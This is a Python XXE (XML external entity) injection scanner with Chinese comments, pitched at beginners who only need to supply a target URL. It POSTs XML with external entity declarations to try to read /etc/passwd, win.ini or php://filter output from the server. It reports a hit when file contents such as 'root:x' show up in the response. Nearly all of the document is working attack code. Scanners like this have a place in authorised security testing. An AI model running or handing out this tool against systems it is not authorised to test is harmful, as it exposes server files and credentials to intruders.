# -*- coding: utf-8 -*-
"""xxe_scan.py —— XXE 外部实体注入（小白版：只填 --url）

给会解析 XML 的接口发一段带外部实体声明的 XML，
如果响应里出现 root:x 或者 [fonts]，说明它真的去读了本地文件。
接口一般是 POST，脚本已经默认 POST + application/xml，你不用改。
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from vuln_common import *   # noqa: F401,F403


def scan(args):
    hdr = headers_of(args)
    hdr.setdefault("Content-Type", "application/xml")
    hits = []
    files = [args.file] if args.file else XXE_FILES
    for target in files:
        body = XXE_TEMPLATE % target
        r = http(args.url, method="POST", data=body, headers=hdr,
                 cookies=cookies_of(args), timeout=args.timeout, proxy=args.proxy)
        if r.status == 0:
            bad("请求失败：" + args.url)
            return hits
        mark, got = find_mark(r.text, TRAV_MARKS)
        if mark:
            hits.append(verdict("high", "xxe", "XXE 读文件（%s）" % mark,
                                "POST body", target, got))
            ok("%s 命中 %s" % (target, mark))
            continue
        if "base64" in target and len(r.text.strip()) > 60:
            hits.append(verdict("mid", "xxe", "疑似 XXE（回显长 base64）",
                                "POST body", target, r.text.strip()[:40]))
        else:
            warn("%s：接口通了但没读到文件" % target)
    return hits


def main():
    ap = base_parser("XXE 扫描：只填 --url，POST + XML 自动拼好")
    ap.add_argument("--file", default="",
                    help="想读的文件；不填就试 /etc/passwd、win.ini、php://filter")
    a = ap.parse_args()
    return done(scan(a), a, "XXE 结论")


if __name__ == "__main__":
    sys.exit(main())
